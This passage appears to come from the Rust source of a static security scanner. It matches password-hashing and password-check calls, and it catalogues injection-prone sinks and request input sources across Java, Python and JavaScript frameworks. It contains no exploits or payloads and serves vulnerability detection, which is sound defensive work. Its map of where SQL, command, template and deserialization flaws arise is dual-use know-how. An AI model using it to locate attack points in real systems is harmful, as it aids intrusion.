    let word = |s: &str| s.split(|c: char| !(c.is_alphanumeric() || c == '_')).any(|w| w == mapper);
    !mapper.is_empty() && ci.file.contains("DefaultTyping(") && ci.file.split(';').any(|s| s.contains("DefaultTyping(") && word(s.split("DefaultTyping(").next().unwrap_or("")))
}

/// Library functions that make a stored password of a plain one, and which argument that is.
pub fn password_made(ci: &CallInfo) -> Option<usize> {
    let r = ci.recv.to_ascii_lowercase();
    match (ci.lang, ci.name) {
        (Lang::Java, "encode") if ci.recv_is(&["PasswordEncoder"], &["passwordencoder", "encoder"]) => Some(0),
        (Lang::Java, "hashpw" | "bcryptHash") => Some(0),
        (Lang::Python, "generate_password_hash" | "make_password" | "set_password" | "hashpw") => Some(0),
        (Lang::Python, "create_user" | "create_superuser") => Some(2),
        (Lang::Python, "hash") if r.contains("pwd_context") || r.contains("bcrypt") || r.contains("hasher") => Some(0),
        (l, "hash" | "hashSync") if l.is_js() && (r.contains("bcrypt") || r.contains("argon2") || r.is_empty() && (ci.file.contains("bcrypt") || ci.file.contains("argon2"))) => Some(0),
        _ => None,
    }
}

/// The person already signed in, as frameworks name them (Django, Flask-Login, Passport): asked for
/// their own password again, nobody else is guessing it.
pub fn signed_in(object: &str) -> bool {
    ["request.user", "self.request.user", "current_user", "req.user", "g.user"].iter().any(|u| object == *u || object.starts_with(&format!("{u}.")))
}

/// Library functions that say whether a password is the right one, and which argument is the password.
fn password_check(ci: &CallInfo) -> Option<ArgSel> {
    let n = ci.name;
    Some(match ci.lang {
        Lang::Java => match n {
            "matches" if ci.recv_is(&["PasswordEncoder", "BcryptUtil", "PasswordEncoderFactories"], &["passwordencoder", "encoder", "bcryptutil"]) => ArgSel::Idx(&[0]),
            "checkpw" => ArgSel::Idx(&[0]),
            "authenticate" if ci.recv_is(&["AuthenticationManager", "ReactiveAuthenticationManager"], &["authenticationmanager"]) => ArgSel::Idx(&[0]),
            "login" if ci.recv_is(&["HttpServletRequest", "Subject"], &["subject"]) => ArgSel::All,
            _ => return None,
        },
        Lang::Python => match n {
            "check_password_hash" => ArgSel::Idx(&[1]),
            "check_password" if !signed_in(ci.recv) => ArgSel::Idx(&[0]),
            "checkpw" => ArgSel::Idx(&[0]),
            "verify" if ["pwd_context", "password_hasher", "ph", "hasher", "bcrypt", "pbkdf2_sha256", "sha256_crypt", "argon2"].iter().any(|r| ci.recv == *r || ci.recv.ends_with(&format!(".{r}"))) => ArgSel::All,
            "authenticate" if ci.file.contains("django.contrib.auth") => ArgSel::All,
            "AuthenticationForm" => ArgSel::All,
            _ => return None,
        },
        _ => match n {
            "compare" | "compareSync" if ci.recv.to_ascii_lowercase().contains("bcrypt") => ArgSel::Idx(&[0]),
            "compare" | "compareSync" if ci.recv.is_empty() && (ci.file.contains("'bcrypt") || ci.file.contains("\"bcrypt")) => ArgSel::Idx(&[0]),
            "verify" if ci.recv.to_ascii_lowercase().contains("argon2") => ArgSel::Idx(&[1]),
            "signInWithPassword" | "signInWithEmailAndPassword" => return None,
            _ => return None,
        },
    })
}

fn java_sinks(ci: &CallInfo, n: &str, out: &mut Vec<SinkMatch>) {
    let stmt = || ci.recv_is(&["Statement", "PreparedStatement", "CallableStatement"], &["statement", "stmt", "st"]);
    let conn = || ci.recv_is(&["Connection"], &["connection", "conn", "con", "getconnection", "getsqlconnection"]);
    if !ci.is_new {
        match n {
            "execute" | "executeQuery" | "executeUpdate" | "executeLargeUpdate" | "addBatch" if stmt() => out.push(sm("sql-injection", ArgSel::Idx(&[0]))),
            "prepareStatement" | "prepareCall" | "nativeSQL" if conn() => out.push(sm("sql-injection", ArgSel::Idx(&[0]))),
            "query" | "queryForObject" | "queryForList" | "queryForMap" | "queryForRowSet" | "queryForLong" | "queryForInt" | "update" | "execute"
                if ci.recv_is(&["JdbcTemplate", "NamedParameterJdbcTemplate", "JdbcOperations"], &["template", "jdbc"]) =>
            {
                out.push(sm("sql-injection", ArgSel::Idx(&[0])))
            }
            "batchUpdate" if ci.recv_is(&["JdbcTemplate", "JdbcOperations"], &["template", "jdbc"]) => out.push(sm("sql-injection", ArgSel::All)),
            "createQuery" | "createNativeQuery" | "createSQLQuery" if ci.recv_is(&["EntityManager", "Session"], &["em", "entitymanager", "session", "getcurrentsession", "opensession"]) => {
                out.push(sm("sql-injection", ArgSel::Idx(&[0])))
            }
            "sql" if ci.recv_is(&["DatabaseClient", "JdbcClient"], &["databaseclient", "jdbcclient"]) => out.push(sm("sql-injection", ArgSel::Idx(&[0]))),
            "exec" if ci.recv_is(&["Runtime"], &["runtime", "getruntime", "r", "rt"]) => out.push(sm("command-injection", ArgSel::All)),
            "command" if ci.recv_is(&["ProcessBuilder"], &["pb", "processbuilder", "builder"]) => out.push(sm("command-injection", ArgSel::All)),
            "print" | "println" | "write" | "printf" | "format" | "append"
                if ci.recv_ty.map_or(false, |t| t == "HttpResponseWriter" || t == "JspWriter") || ci.recv.ends_with("getWriter()") =>
            {
                out.push(sm("xss", ArgSel::All))
            }
            "search" if ci.recv_is(&["DirContext", "InitialDirContext", "LdapContext", "InitialLdapContext", "DirContextAdapter", "LdapTemplate"], &["ctx", "context", "dircontext", "ldap", "getdircontext"]) => {
                out.push(sm("ldap-injection", ArgSel::Idx(&[0, 1])))
            }
            "compile" | "evaluate" if ci.recv_is(&["XPath"], &["xpath", "xp"]) => out.push(sm("xpath-injection", ArgSel::Idx(&[0]))),
            // dom4j: XPath on a node
            "selectNodes" | "selectSingleNode" | "createXPath" if ci.file.contains("org.dom4j") || ci.file.contains("org.jdom") => out.push(sm("xpath-injection", ArgSel::Idx(&[0]))),
            "setAttribute" | "putValue" if ci.recv_is(&["HttpSession"], &["session", "getsession"]) => out.push(sm("trust-boundary", ArgSel::All)),
            "sendRedirect" if ci.recv_is(&["HttpServletResponse", "ServletResponse"], &["response", "resp", "res"]) => out.push(sm("open-redirect", ArgSel::Idx(&[0]))),
            // JAX-RS and Micronaut answers, Spring's Location header, a Vaadin page
            "seeOther" | "temporaryRedirect" | "redirect" | "permanentRedirect" if ci.recv == "Response" || ci.recv == "HttpResponse" || ci.recv == "ServerResponse" => out.push(sm("open-redirect", ArgSel::Idx(&[0]))),
            "location" if ci.recv.starts_with("ResponseEntity.") || ci.recv.starts_with("Response.") => out.push(sm("open-redirect", ArgSel::Idx(&[0]))),
            "setLocation" if ci.recv.ends_with("getPage()") || ci.recv_is(&["Page"], &[]) => out.push(sm("open-redirect", ArgSel::Idx(&[0]))),
            "eval" if ci.recv_is(&["ScriptEngine"], &["engine", "scriptengine"]) => out.push(sm("code-injection", ArgSel::Idx(&[0]))),
            // expression languages that can call any Java method: MVEL, OGNL, JEXL, Groovy, EL
            "eval" | "executeExpression" | "compileExpression" if ci.full_is(&["MVEL.eval", "MVEL.executeExpression", "MVEL.compileExpression"]) => out.push(sm("code-injection", ArgSel::Idx(&[0]))),
            "getValue" | "parseExpression" | "setValue" if ci.full_is(&["Ognl.getValue", "Ognl.parseExpression", "Ognl.setValue"]) => out.push(sm("code-injection", ArgSel::Idx(&[0]))),
            "createExpression" | "createScript" if ci.recv_is(&["JexlEngine"], &["jexl"]) => out.push(sm("code-injection", ArgSel::Idx(&[0]))),
            "evaluate" | "parse" if ci.recv_is(&["GroovyShell"], &["groovyshell"]) => out.push(sm("code-injection", ArgSel::Idx(&[0]))),
            "createValueExpression" | "createMethodExpression" if ci.recv_is(&["ExpressionFactory"], &["expressionfactory"]) => out.push(sm("code-injection", ArgSel::Idx(&[1]))),
            "parseExpression" if ci.recv_is(&["ExpressionParser", "SpelExpressionParser"], &["parser"]) => out.push(sm("code-injection", ArgSel::Idx(&[0]))),
            "getForObject" | "getForEntity" | "postForObject" | "postForEntity" | "exchange" | "put" | "delete"
                if ci.recv_is(&["RestTemplate"], &["resttemplate"]) =>
            {
                out.push(sm("ssrf", ArgSel::Idx(&[0])))
            }
            // Micronaut's client; JAX-RS's
            "GET" | "POST" | "PUT" | "DELETE" | "PATCH" if ci.recv.ends_with("HttpRequest") => out.push(sm("ssrf", ArgSel::Idx(&[0]))),
            "retrieve" | "exchange" if ci.file.contains("io.micronaut.http.client") => out.push(sm("ssrf", ArgSel::Idx(&[0]))),
            "target" if ci.file.contains("ws.rs.client") => out.push(sm("ssrf", ArgSel::Idx(&[0]))),
            // readers that build whatever object the text names
            "load" | "loadAll" if ci.recv_is(&["Yaml"], &["yaml"]) && ci.file.contains("snakeyaml") && !ci.file.contains("SafeConstructor") => out.push(sm("unsafe-deserialization", ArgSel::Idx(&[0]))),
            "fromXML" if ci.recv_is(&["XStream"], &["xstream"]) => out.push(sm("unsafe-deserialization", ArgSel::Idx(&[0]))),
            "readValue" | "convertValue" if typed_by_input(ci) => out.push(sm("unsafe-deserialization", ArgSel::Idx(&[0]))),
            "deserialize" if ci.recv.ends_with("SerializationUtils") => out.push(sm("unsafe-deserialization", ArgSel::Idx(&[0]))),
            "readClassAndObject" => out.push(sm("unsafe-deserialization", ArgSel::Idx(&[0]))),
            // templates compiled from text: Handlebars.java, Pebble, Jinjava, Groovy, Qute, JMustache
            "compileInline" | "getLiteralTemplate" => out.push(sm("template-injection", ArgSel::Idx(&[0]))),
            "createTemplate" if ci.recv_is(&["TemplateEngine"], &[]) => out.push(sm("template-injection", ArgSel::Idx(&[0]))),
            "render" if ci.recv_is(&["Jinjava"], &["jinjava"]) => out.push(sm("template-injection", ArgSel::Idx(&[0]))),
            "parse" if ci.file.contains("io.quarkus.qute") && ci.recv_is(&["Engine"], &["engine"]) => out.push(sm("template-injection", ArgSel::Idx(&[0]))),
            // every same-named field of one object into another (Spring: from, to; Commons: to, from),
            // unless the call lists the ones to leave out
            "copyProperties" if ci.recv.ends_with("BeanUtils") && ci.nargs == 2 => {
                let commons = ci.file.contains("commons.beanutils") || ci.recv.contains("commons.beanutils");
                out.push(sm("mass-assignment", if commons { ArgSel::Idx(&[1]) } else { ArgSel::Idx(&[0]) }))
            }
            "populate" if ci.recv.ends_with("BeanUtils") => out.push(sm("mass-assignment", ArgSel::Idx(&[1]))),
            "evaluate" if ci.full_is(&["Velocity.evaluate"]) || (ci.file.contains("org.apache.velocity") && ci.nargs == 4) => out.push(sm("template-injection", ArgSel::Idx(&[3]))),
            // what an error said, handed to whoever asked
            "body" | "entity" | "sendError" | "addFlashAttribute" | "addAttribute" | "addObject" | "badRequest" | "serverError" => {
                out.push(sm("error-disclosure", ArgSel::All));
                if matches!(n, "body" | "entity") {
                    out.push(sm("sensitive-response", ArgSel::All));
                }
            }
            "putTemplate" if ci.file.contains("StringTemplateLoader") => out.push(sm("template-injection", ArgSel::Idx(&[1]))),
            "readString" | "readAllBytes" | "readAllLines" | "lines" | "newInputStream" | "newOutputStream" | "newBufferedReader" | "newBufferedWriter" | "write" | "writeString"
            | "delete" | "deleteIfExists" | "createDirectories" | "createFile" | "readAttributes" | "list" | "walk" | "newByteChannel"
                if ci.full.starts_with("Files.") || ci.full.starts_with("java.nio.file.Files.") =>
            {
                out.push(sm("path-traversal", ArgSel::Idx(&[0])))
            }
            "copy" | "move" if ci.full.starts_with("Files.") || ci.full.starts_with("java.nio.file.Files.") => out.push(sm("path-traversal", ArgSel::Idx(&[1]))),
            // commons-io, ImageIO: a file by its path or as a File
            _ if ci.recv.ends_with("FileUtils") && !n.starts_with("get") => out.push(sm("path-traversal", ArgSel::All)),
            "read" if ci.recv.ends_with("ImageIO") => out.push(sm("path-traversal", ArgSel::Idx(&[0]))),
            "getResourceAsStream" | "getResource" => out.push(sm("path-traversal", ArgSel::Idx(&[0]))),
            // MultipartFile.transferTo(dest): written where the path says
            "transferTo" if ci.nargs == 1 => out.push(sm("path-traversal", ArgSel::Idx(&[0]))),
            // outbound HTTP to a URL the caller chose
            "newBuilder" if ci.full.contains("HttpRequest") => out.push(sm("ssrf", ArgSel::Idx(&[0]))),
            "uri" if ci.file.contains("WebClient") || ci.file.contains("RestClient") || ci.file.contains("HttpRequest") => out.push(sm("ssrf", ArgSel::Idx(&[0]))),
            "connect" if ci.full_is(&["Jsoup.connect"]) => out.push(sm("ssrf", ArgSel::Idx(&[0]))),
            "url" if ci.file.contains("okhttp3") => out.push(sm("ssrf", ArgSel::Idx(&[0]))),
            "getForObject" | "getForEntity" | "postForObject" | "postForEntity" | "exchange"
                if ci.file.contains("RestTemplate") && !ci.recv_is(&["RestTemplate"], &["resttemplate"]) =>
            {
                out.push(sm("ssrf", ArgSel::Idx(&[0])))
            }
            _ => {}
        }
    } else {
        match n {
            "FileInputStream" | "FileOutputStream" | "FileReader" | "FileWriter" | "RandomAccessFile" | "ZipFile" | "FileSystemResource" | "PathResource" | "UrlResource" | "Scanner" | "PrintWriter" => {
                out.push(sm("path-traversal", ArgSel::Idx(&[0])))
            }
            "ProcessBuilder" => out.push(sm("command-injection", ArgSel::All)),
            "ObjectInputStream" | "XMLDecoder" => out.push(sm("unsafe-deserialization", ArgSel::Idx(&[0]))),
            "HttpGet" | "HttpPost" | "HttpPut" | "HttpDelete" => out.push(sm("ssrf", ArgSel::Idx(&[0]))),
            "URL" => out.push(sm("ssrf", ArgSel::Idx(&[0]))),
            "ResponseEntity" => {
                out.push(sm("error-disclosure", ArgSel::Idx(&[0])));
                out.push(sm("sensitive-response", ArgSel::Idx(&[0])))
            }
            "RedirectView" => out.push(sm("open-redirect", ArgSel::Idx(&[0]))),
            // Vaadin: markup as it is
            "Html" if ci.file.contains("com.vaadin") => out.push(sm("xss", ArgSel::Idx(&[0]))),
            // FreeMarker: new Template(name, sourceText, cfg) compiles the text as a template
            "Template" if ci.file.contains("freemarker") && ci.nargs >= 2 => out.push(sm("template-injection", ArgSel::Idx(&[1]))),
            _ => {}
        }
    }
}

fn python_sinks(ci: &CallInfo, n: &str, out: &mut Vec<SinkMatch>) {
    let f = ci.full;
    match n {
        "execute" | "executemany" | "executescript" | "raw" | "mogrify"
            if ci.recv_is(&[], &["cursor", "cur", "c", "db", "conn", "connection", "con", "session", "engine", "objects", "execute"]) || ci.recv.contains("cursor") =>
        {
            out.push(sm("sql-injection", ArgSel::Idx(&[0])))
        }
        // SQLAlchemy text(): the string is raw SQL; values belong in bound parameters
        "text" if (f == "text" || f.ends_with("sqlalchemy.text") || f == "sa.text" || f == "sql.text") && ci.file.contains("sqlalchemy") => {
            out.push(sm("sql-injection", ArgSel::Idx(&[0])))
        }
        "system" | "popen" if ci.full_is(&["os.system", "os.popen"]) => out.push(sm("command-injection", ArgSel::Idx(&[0]))),
        "getoutput" | "getstatusoutput" if f.starts_with("subprocess.") || f == n => out.push(sm("command-injection", ArgSel::Idx(&[0]))),
        "call" | "run" | "Popen" | "check_output" | "check_call" if f.starts_with("subprocess.") || (f == n && ci.file.contains("subprocess")) => {
            // Without shell=True a list argument cannot inject; with shell=True the string is parsed by /bin/sh.
            if ci.kw("shell").map_or(false, |v| v == "True") {
                out.push(sm("command-injection", ArgSel::Idx(&[0])));
            } else {
                out.push(SinkMatch { rule: "command-injection", args: ArgSel::Idx(&[0]), object_only: false });
            }
        }
        "eval" | "exec" | "compile" if f == n => out.push(sm("code-injection", ArgSel::Idx(&[0]))),
        "open" if f == "open" || f == "io.open" || f == "codecs.open" => out.push(sm("path-traversal", ArgSel::Idx(&[0]))),
        "send_file" if f == n || f.ends_with("flask.send_file") => out.push(sm("path-traversal", ArgSel::Idx(&[0]))),
        // archives and compressed files opened by path
        "open" | "TarFile" | "BZ2File" | "GzipFile" | "LZMAFile" | "ZipFile"
            if ["tarfile.", "bz2.", "gzip.", "lzma.", "zipfile."].iter().any(|m| f.starts_with(m)) || matches!(f, "TarFile" | "BZ2File" | "GzipFile" | "ZipFile") =>
        {
            out.push(sm("path-traversal", ArgSel::Idx(&[0])))
        }
        // an upload saved where the path says (werkzeug FileStorage.save, Pillow Image.save)
        "save" if ci.nargs >= 1 && {
            let r = ci.recv.to_ascii_lowercase();
            // Django storages too (FileSystemStorage / default_storage.save(name, content)): older Django keeps `..` in the name
            r == "f" || r.contains("storage") || r == "shelf" || r == "fs" || ["file", "upload", "image", "img", "photo", "avatar", "attachment", "document", "picture"].iter().any(|k| r == *k || r.ends_with(k))
        } => out.push(sm("path-traversal", ArgSel::Idx(&[0]))),
        "remove" | "unlink" | "rmdir" | "removedirs" | "listdir" | "makedirs" if f.starts_with("os.") => out.push(sm("path-traversal", ArgSel::Idx(&[0]))),
        "rmtree" | "copy" | "copyfile" | "move" if f.starts_with("shutil.") => out.push(sm("path-traversal", ArgSel::Idx(&[0, 1]))),
        "loads" | "load" if ci.full_is(&["pickle.loads", "pickle.load", "cPickle.loads", "marshal.loads", "dill.loads", "shelve.open"]) => {
            out.push(sm("unsafe-deserialization", ArgSel::Idx(&[0])))
        }
        "load" | "load_all" if f.starts_with("yaml.") && !ci.kw("Loader").map_or(false, |l| l.contains("Safe")) => out.push(sm("unsafe-deserialization", ArgSel::Idx(&[0]))),
        "decode" if f == "jsonpickle.decode" => out.push(sm("unsafe-deserialization", ArgSel::Idx(&[0]))),
        "render_template_string" | "from_string" => out.push(sm("template-injection", ArgSel::Idx(&[0]))),
        "Template" if f == "Template" || f == "jinja2.Template" => out.push(sm("template-injection", ArgSel::Idx(&[0]))),
        "Markup" | "mark_safe" | "HttpResponse" | "HTMLResponse" => out.push(sm("xss", ArgSel::Idx(&[0]))),
        // Starlette / FastAPI / aiohttp responses told they carry HTML
        "Response" if ci.kwargs.iter().any(|(k, v)| (k == "media_type" || k == "content_type") && v.contains("html")) => out.push(sm("xss", ArgSel::Idx(&[0]))),
        "get" | "post" | "put" | "delete" | "head" | "patch" | "request" if f.starts_with("requests.") || f.starts_with("httpx.") => {
            out.push(sm("ssrf", if n == "request" { ArgSel::Idx(&[1]) } else { ArgSel::Idx(&[0]) }))
        }
        "urlopen" | "Request" if f.contains("urllib") || f == n => out.push(sm("ssrf", ArgSel::Idx(&[0]))),
        "redirect" | "HttpResponseRedirect" | "HttpResponsePermanentRedirect" | "RedirectResponse" => out.push(sm("open-redirect", ArgSel::Idx(&[0]))),
        // pymongo / motor: a filter dict from the request can carry operators ($ne, $where, $regex)
        "find" | "find_one" | "find_one_and_update" | "find_one_and_delete" | "find_one_and_replace" | "update_one" | "update_many" | "replace_one" | "delete_one"
        | "delete_many" | "count_documents" | "aggregate" | "distinct"
            if ci.file.contains("pymongo") || ci.file.contains("motor") || ci.file.contains("mongoengine") || ci.file.contains("MongoClient") =>
        {
            out.push(SinkMatch { rule: "nosql-injection", args: ArgSel::Idx(if n == "distinct" { &[1] } else { &[0] }), object_only: true })
        }
        // aiohttp raises a redirect class with the target; `redirect_class` is the usual name for a configurable one
        "HTTPFound" | "HTTPMovedPermanently" | "HTTPSeeOther" | "HTTPTemporaryRedirect" | "HTTPPermanentRedirect" | "redirect_class" => out.push(sm("open-redirect", ArgSel::Idx(&[0]))),
        // cherrypy
        "serve_file" | "serve_download" => out.push(sm("path-traversal", ArgSel::Idx(&[0]))),
        // python-ldap: search_s(base, scope, filterstr); ldap3: Connection.search(search_base, search_filter)
        "search_s" | "search_ext_s" | "search_st" if ci.recv_is(&[], &["conn", "ldap", "l", "connection", "con"]) => out.push(sm("ldap-injection", ArgSel::Idx(&[0, 2]))),
        "search" if ci.recv_is(&[], &["conn", "ldap", "l", "connection", "con"]) => out.push(sm("ldap-injection", ArgSel::Idx(&[0, 1]))),
        "xpath" => out.push(sm("xpath-injection", ArgSel::Idx(&[0]))),
        "parseString" | "parse" | "fromstring" | "XML" | "iterparse"
            if (f.contains("minidom") || f.contains("pulldom") || f.contains("sax") || f.contains("etree"))
                && (ci.file.contains("feature_external_ges, True") || ci.file.contains("resolve_entities=True") || ci.file.contains("feature_external_pes, True")) =>
        {
            out.push(sm("xxe", ArgSel::Idx(&[0])))
        }
        "XPath" | "ETXPath" if f.contains("etree") => out.push(sm("xpath-injection", ArgSel::Idx(&[0]))),
        "select" | "iter_select" if f.starts_with("elementpath.") => out.push(sm("xpath-injection", ArgSel::Idx(&[1]))),
        "exists" | "isfile" | "isdir" | "getsize" | "getmtime" if f.starts_with("os.path.") => out.push(sm("path-traversal", ArgSel::Idx(&[0]))),
        "FileResponse" => out.push(sm("path-traversal", ArgSel::Idx(&[0]))),
        "send_from_directory" => out.push(sm("path-traversal", ArgSel::Idx(&[1]))),
        _ => {}
    }
}

/// libxmljs entity expansion on: `{ noent: true }` in the call, or an options object with it in the file.
fn js_noent(ci: &CallInfo) -> bool {
    if ci.kwargs.iter().any(|(k, v)| k == "noent" && v.trim() == "true") {
        return true;
    }
    ci.file.lines().any(|l| {
        let t = l.trim_start();
        !t.starts_with("//") && !t.starts_with('*') && t.replace(' ', "").contains("noent:true")
    })
}

fn js_sinks(ci: &CallInfo, n: &str, out: &mut Vec<SinkMatch>) {
    let f = ci.full;
    let has_cp = ci.file.contains("child_process");
    // `import { readFileSync } from 'fs'` / `const { readFile } = require('node:fs/promises')`
    let has_fs = ["'fs'", "\"fs\"", "'node:fs", "\"node:fs", "'fs/promises'", "\"fs/promises\"", "'fs-extra'", "\"fs-extra\""].iter().any(|m| ci.file.contains(m));
    if ci.is_new {
        match n {
            "Function" => out.push(sm("code-injection", ArgSel::All)),
            "Script" if f.contains("vm") || ci.file.contains("'vm'") || ci.file.contains("\"vm\"") => out.push(sm("code-injection", ArgSel::Idx(&[0]))),
            // Fetch-API responses (Next.js / Remix / Hono route handlers) that declare HTML
            "Response" | "NextResponse" if ci.kwargs.iter().any(|(k, v)| k == "headers" && v.to_ascii_lowercase().contains("text/html")) => out.push(sm("xss", ArgSel::Idx(&[0]))),
            _ => {}
        }
        return;
    }
    let dbish = |r: &str| {
        let r = r.to_ascii_lowercase();
        ["db", "conn", "connection", "pool", "client", "sequelize", "knex", "mysql", "pg", "sql", "database", "query", "trx", "tx", "models", "prisma"]
            .iter()
            .any(|k| r == *k || r.ends_with(&format!(".{k}")) || r.contains(k))
            // TypeORM: DataSource, Repository, EntityManager and QueryRunner all run raw SQL with .query()
            || ["datasource", "repository", "queryrunner", "entitymanager"].iter().any(|k| r.contains(k))
            || ["repo", "manager", ".em"].iter().any(|k| r.ends_with(k)) || r == "em"
    };
    // a TypeORM query builder's clauses are raw SQL; values belong in the parameter object
    let qb = || {
        let r = ci.recv.to_ascii_lowercase();
        ci.file.contains("createQueryBuilder") && (r.contains("querybuilder") || r == "qb" || r.ends_with(".qb") || r.ends_with("qb") || r.contains("builder") || r == "query" || r.ends_with("query"))
    };
    match n {
        "query" | "raw" | "execute" if dbish(ci.recv) => out.push(sm("sql-injection", ArgSel::Idx(&[0]))),
        "where" | "andWhere" | "orWhere" | "having" | "andHaving" | "orHaving" | "orderBy" | "addOrderBy" | "groupBy" | "addGroupBy" | "select" | "addSelect" if qb() => {
            out.push(sm("sql-injection", ArgSel::Idx(&[0])))
        }
        "$queryRawUnsafe" | "$executeRawUnsafe" | "whereRaw" | "orderByRaw" | "havingRaw" | "joinRaw" => out.push(sm("sql-injection", ArgSel::Idx(&[0]))),
        // pg-promise runs its first argument: db.one / many / any / none / oneOrNone / manyOrNone / result / multi
        "one" | "many" | "any" | "none" | "oneOrNone" | "manyOrNone" | "result" | "multi" | "multiResult" if ci.file.contains("pg-promise") && dbish(ci.recv) => {
            out.push(sm("sql-injection", ArgSel::Idx(&[0])))
        }
        // sqlite3 / better-sqlite3: db.all / get / run / each / exec / prepare
        "all" | "get" | "run" | "each" | "exec" | "prepare" if (ci.file.contains("sqlite3") || ci.file.contains("better-sqlite")) && dbish(ci.recv) && ci.nargs >= 1 => {
            out.push(sm("sql-injection", ArgSel::Idx(&[0])))
        }
        // libxmljs with { noent: true } expands external entities: the document can read local files (XXE)
        "parseXml" | "parseXmlString" | "parseXmlAsync" | "parseXmlStringAsync" if ci.file.contains("libxml") && js_noent(ci) => out.push(sm("xxe", ArgSel::Idx(&[0]))),
        "exec" | "execSync" if has_cp && (ci.recv.is_empty() || ci.recv.contains("child_process") || ci.recv == "cp" || ci.recv.ends_with("childProcess")) => {
            out.push(sm("command-injection", ArgSel::Idx(&[0])))
        }
        // with { shell: true } the argument list is joined into one shell command line too
        "spawn" | "spawnSync" | "execFile" | "execFileSync" if has_cp && ci.kwargs.iter().any(|(k, v)| k == "shell" && v != "false") => {
            out.push(sm("command-injection", ArgSel::Idx(&[0, 1])))
        }
        "spawn" | "spawnSync" | "execFile" | "execFileSync" if has_cp => out.push(sm("command-injection", ArgSel::Idx(&[0]))),
        "eval" if ci.recv.is_empty() || ci.recv == "window" || ci.recv == "global" => out.push(sm("code-injection", ArgSel::Idx(&[0]))),
        "setTimeout" | "setInterval" if ci.recv.is_empty() => out.push(sm("code-injection", ArgSel::Idx(&[0]))),
        "runInNewContext" | "runInThisContext" | "runInContext" | "compileFunction" => out.push(sm("code-injection", ArgSel::Idx(&[0]))),
        "readFile" | "readFileSync" | "createReadStream" | "writeFile" | "writeFileSync" | "appendFile" | "appendFileSync" | "createWriteStream" | "unlink"
        | "unlinkSync" | "readdir" | "readdirSync" | "rm" | "rmSync" | "rmdir" | "rmdirSync" | "open" | "openSync" | "access" | "stat" | "statSync"
            if ci.recv == "fs" || ci.recv == "fs.promises" || ci.recv == "fsp" || ci.recv.ends_with("promises") || ci.recv == "fse" || (ci.recv.is_empty() && has_fs) =>
        {
            out.push(sm("path-traversal", ArgSel::Idx(&[0])))
        }
        "sendFile" | "download" if ci.recv_is(&[], &["res", "response", "reply"]) && ci.nargs < 2 => out.push(sm("path-traversal", ArgSel::Idx(&[0]))),
        "send" | "write" | "end" if ci.recv_is(&[], &["res", "response"]) => out.push(sm("xss", ArgSel::Idx(&[0]))),
        // a chain that states HTML: res.type('html').send(x), res.status(200).set('Content-Type', 'text/html').send(x),
        // reply.type('text/html').send(x) (a bare res.status(201).send(row) sends an object as JSON)
        "send" if {
            let r: String = ci.recv.chars().filter(|c| !c.is_whitespace()).collect();
            let chain = |base: &str| r.starts_with(&format!("{base}.")) && r[base.len() + 1..].split(").").all(|seg| ["status(", "type(", "set(", "header(", "setHeader(", "cookie(", "vary(", "append(", "location("].iter().any(|k| seg.starts_with(k)));
            let lr = r.to_ascii_lowercase();
            (chain("res") || chain("response") || chain("reply") || chain("rep")) && lr.contains("html")
        } => out.push(sm("xss", ArgSel::Idx(&[0]))),
        "write" | "writeln" if ci.recv == "document" => out.push(sm("xss", ArgSel::All)),
        "insertAdjacentHTML" => out.push(sm("xss", ArgSel::Idx(&[1]))),
        "html" | "append" | "prepend" | "after" | "before" | "replaceWith" if ci.recv.starts_with('$') || ci.recv.starts_with("jQuery") => out.push(sm("xss", ArgSel::Idx(&[0]))),
        "redirect" if ci.recv_is(&[], &["res", "response", "ctx", "reply"]) => out.push(sm("open-redirect", ArgSel::All)),
        "fetch" if ci.recv.is_empty() || ci.recv == "window" => out.push(sm("ssrf", ArgSel::Idx(&[0]))),
        "get" | "post" | "put" | "delete" | "request" | "head" | "patch" if ci.recv == "axios" || ci.recv == "http" || ci.recv == "https" || ci.recv == "got" || ci.recv == "superagent" || ci.recv == "needle" => {
            out.push(sm("ssrf", ArgSel::Idx(&[0])))
        }
        "axios" | "got" | "request" if ci.recv.is_empty() && (ci.file.contains("'axios'") || ci.file.contains("'got'") || ci.file.contains("'request'") || ci.file.contains("\"axios\"") || ci.file.contains("\"request\"")) => {
            out.push(sm("ssrf", ArgSel::Idx(&[0])))
        }
        "unserialize" => out.push(sm("unsafe-deserialization", ArgSel::Idx(&[0]))),
        "render" | "compile" | "renderString" if ci.recv == "ejs" || ci.recv == "pug" || ci.recv == "Handlebars" || ci.recv == "handlebars" || ci.recv == "nunjucks" => {
            out.push(sm("template-injection", ArgSel::Idx(&[0])))
        }
        "find" | "findOne" | "findOneAndUpdate" | "findOneAndDelete" | "findOneAndReplace" | "updateOne" | "updateMany" | "replaceOne" | "deleteOne"
        | "deleteMany" | "countDocuments" | "count" | "exists" | "where" | "aggregate"
            if ci.file.contains("mongo") || ci.file.contains("mongoose") =>
        {
            out.push(SinkMatch { rule: "nosql-injection", args: ArgSel::Idx(&[0]), object_only: true })
        }
        // (distinct(field, filter): the filter is the second argument.)
        "distinct" if ci.file.contains("mongo") || ci.file.contains("mongoose") => {
            out.push(SinkMatch { rule: "nosql-injection", args: ArgSel::Idx(&[1]), object_only: true })
        }
        _ => {}
    }
}

/// Where attacker input enters through a call.
pub struct SourceHit {
    pub channel: String,
    pub weak_random: bool,
}

pub fn source_call(ci: &CallInfo, first_arg_lit: Option<&str>) -> Option<SourceHit> {
    let n = ci.name;
    let lit = |what: &str| match first_arg_lit {
        Some(l) => format!("the `{l}` {what}"),
        None => format!("a {what}"),
    };
    match ci.lang {
        Lang::Java => {
            if ci.is_new {
                return match n {
                    "Random" => Some(SourceHit { channel: "java.util.Random".into(), weak_random: true }),
                    _ => None,
                };
            }
            let req = || ci.recv_is(&["HttpServletRequest", "ServletRequest", "HttpServletRequestWrapper"], &["request", "req", "httprequest", "servletrequest"]);
            match n {
                "getParameter" if req() => Some(SourceHit { channel: lit("request parameter"), weak_random: false }),
                "getParameterValues" | "getParameterMap" | "getParameterNames" if req() => Some(SourceHit { channel: "request parameters".into(), weak_random: false }),
                "getHeader" | "getHeaders" if req() => Some(SourceHit { channel: lit("HTTP header"), weak_random: false }),
                "getHeaderNames" if req() => Some(SourceHit { channel: "HTTP header names".into(), weak_random: false }),
                "getCookies" if req() => Some(SourceHit { channel: "a cookie".into(), weak_random: false }),
                "getQueryString" if req() => Some(SourceHit { channel: "the query string".into(), weak_random: false }),
                "getInputStream" | "getReader" | "getPart" | "getParts" if req() => Some(SourceHit { channel: "the request body".into(), weak_random: false }),
                "getPathInfo" | "getRequestURI" | "getRequestURL" | "getServletPath" if req() => Some(SourceHit { channel: "the request path".into(), weak_random: false }),
                // WebFlux: the request off the exchange; a functional handler's request
